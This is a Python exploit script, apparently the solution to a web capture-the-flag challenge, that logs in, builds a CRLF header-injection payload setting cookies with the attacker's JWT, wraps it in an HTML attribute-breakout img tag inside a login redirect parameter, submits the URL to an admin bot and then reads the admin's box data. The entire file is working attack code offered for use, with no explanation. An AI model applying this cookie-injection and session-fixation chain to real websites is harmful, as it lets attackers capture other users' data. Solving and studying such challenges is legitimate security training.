import time
import requests
from urllib.parse import quote

BASE_URL = ""
USERNAME = "solver"
PASSWORD = "pass123"

s = requests.Session()

login = s.post(f"{BASE_URL}/login", json={
    "username": USERNAME,
    "password": PASSWORD
})

try:
    data = login.json()
except ValueError:
    data = {}

if "token" not in data:
    reg = s.post(f"{BASE_URL}/register", json={
        "username": USERNAME,
        "password": PASSWORD
    })
    if reg.status_code not in (200, 201, 400, 409):
        raise RuntimeError(f"Registration failed: {reg.status_code} {reg.text}")

    login = s.post(f"{BASE_URL}/login", json={
        "username": USERNAME,
        "password": PASSWORD
    })
    login.raise_for_status()
    data = login.json()

token = data["token"]

crlf = f"\r\nSet-Cookie: jwt={token}; Path=/getBoxData\r\nSet-Cookie: jwt={token}; Path=/storeBox"
img_src = "/csp-report?x=" + quote(crlf, safe="")
html_payload = f'"><img src="{img_src}">'
target = f"{BASE_URL}/login.html?redirect={quote(html_payload, safe='')}"

r = s.post(f"{BASE_URL}/sendAdminURL", json={"url": target})
r.raise_for_status()
print("Admin bot:", r.text)

time.sleep(15)

r = s.post(f"{BASE_URL}/readBoxData", json={
    "boxId": 3,
    "password": PASSWORD
})
r.raise_for_status()

try:
    print(r.json())
except ValueError:
    print(r.text)
